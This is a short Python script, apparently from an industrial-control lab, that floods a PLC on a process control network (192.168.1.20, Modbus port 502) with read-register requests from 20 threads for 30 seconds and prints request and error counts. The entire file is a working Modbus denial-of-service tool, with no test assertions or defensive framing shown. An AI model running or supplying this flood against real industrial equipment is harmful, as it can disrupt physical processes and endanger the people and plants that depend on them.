import threading
import time
import sys
sys.path.insert(0, "/app")
from src.common.modbus import read_registers, ModbusException

TARGET_IP = "192.168.1.20"   # plc2, on the PCN network
TARGET_PORT = 502
NUM_THREADS = 20
DURATION = 30                 # seconds

stop_flag = threading.Event()
stats = {"requests": 0, "errors": 0}
lock = threading.Lock()

def flood_worker():
    while not stop_flag.is_set():
        try:
            read_registers(TARGET_IP, TARGET_PORT, function=0x03, address=0, count=1, timeout=1.0)
            with lock:
                stats["requests"] += 1
        except Exception:
            with lock:
                stats["errors"] += 1

def main():
    print(f"Flooding {TARGET_IP}:{TARGET_PORT} with {NUM_THREADS} threads for {DURATION}s")
    threads = [threading.Thread(target=flood_worker) for _ in range(NUM_THREADS)]
    start = time.time()
    for t in threads:
        t.start()

    while time.time() - start < DURATION:
        time.sleep(1)
        with lock:
            print(f"[{int(time.time()-start)}s] requests={stats['requests']} errors={stats['errors']}")

    stop_flag.set()
    for t in threads:
        t.join()
    print(f"Done. requests={stats['requests']} errors={stats['errors']}")

if __name__ == "__main__":
    main()
